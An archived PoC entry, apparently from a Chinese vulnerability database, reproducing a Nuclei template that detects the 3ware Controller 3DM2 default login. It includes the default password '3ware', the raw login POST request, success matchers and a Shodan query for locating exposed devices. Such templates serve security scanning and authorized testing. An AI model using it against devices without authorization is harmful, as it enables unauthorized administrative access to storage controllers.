---
title: '3ware-default-login: 3ware Controller 3DM2 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 3ware Controller 3DM2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/3ware-default-login.yaml
biupoc_url: https://poc.biu.life/ti/NIAeE9aRPX1iCNTg4i3KXGRuLzjipCgLMEWCag02sdIC9uAIunXKuVwd-1uOLWL-jVUgYOnBhSAJip8ORmS5UqmGDMoyIXoj1FE
references:
- https://www.thomas-krenn.com/en/wiki/3ware_Controller_3DM2_Password
- https://s4e.io/tools/3ware-controller-3dm2-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/3ware-default-login.yaml
- https://joshua.hoblitt.com/rtfm/2008/11/default_password_for_3ware_3dm2_daemon/
- https://default-password.info/3ware/3dm
- https://www.hardreset.info/devices/3ware/3ware-3dm/faq/default-login/default-login/
- https://www.broadcom.com/support/knowledgebase/1211161467463/default-administrator-password-for-3dm2
- https://wiki.nikhil.io/Resettings_3ware's_3DM2_Password
---

# 3ware-default-login: 3ware Controller 3DM2 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NIAeE9aRPX1iCNTg4i3KXGRuLzjipCgLMEWCag02sdIC9uAIunXKuVwd-1uOLWL-jVUgYOnBhSAJip8ORmS5UqmGDMoyIXoj1FE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：3ware Controller 3DM2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The default password for logging in to the 3DM2 web interface of a 3ware controller is "3ware" for both the Administrator and User accounts.

## PoC

```yaml
id: 3ware-default-login

info:
  name: 3ware Controller 3DM2 - Default Login
  author: ritikchaddha
  severity: high
  description: |
    The default password for logging in to the 3DM2 web interface of a 3ware controller is "3ware" for both the Administrator and User accounts.
  reference:
    - https://www.thomas-krenn.com/en/wiki/3ware_Controller_3DM2_Password
  metadata:
    max-request: 1
    shodan-query: title:"3ware"
  tags: default-login,3ware,3dm2,vuln

http:
  - raw:
      - |
        POST /login.html HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        whopwd={{username}}&thepwd={{password}}

    attack: pitchfork
    payloads:
      username:
        - a
      password:
        - 3ware

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'now logged in'

      - type: word
        part: set_cookie
        words:
          - 'TDMUSER='

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a24d108b1be97d5c0c19766c06623fa7327baf8f02a6616f2fe508940bf4d8cb02206dfdbc3db4338ee26388aa38491b98904873941a5754eac522b1c438736a9eed:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_3ware-default-login-3ware-controller-3dm2-default-login.yaml`](../../pocs/2025/2025_3ware-default-login-3ware-controller-3dm2-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/3ware-default-login.yaml
- https://www.thomas-krenn.com/en/wiki/3ware_Controller_3DM2_Password
- https://s4e.io/tools/3ware-controller-3dm2-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/3ware-default-login.yaml
- https://joshua.hoblitt.com/rtfm/2008/11/default_password_for_3ware_3dm2_daemon/
- https://default-password.info/3ware/3dm
- https://www.hardreset.info/devices/3ware/3ware-3dm/faq/default-login/default-login/
- https://www.broadcom.com/support/knowledgebase/1211161467463/default-administrator-password-for-3dm2
- https://wiki.nikhil.io/Resettings_3ware's_3DM2_Password
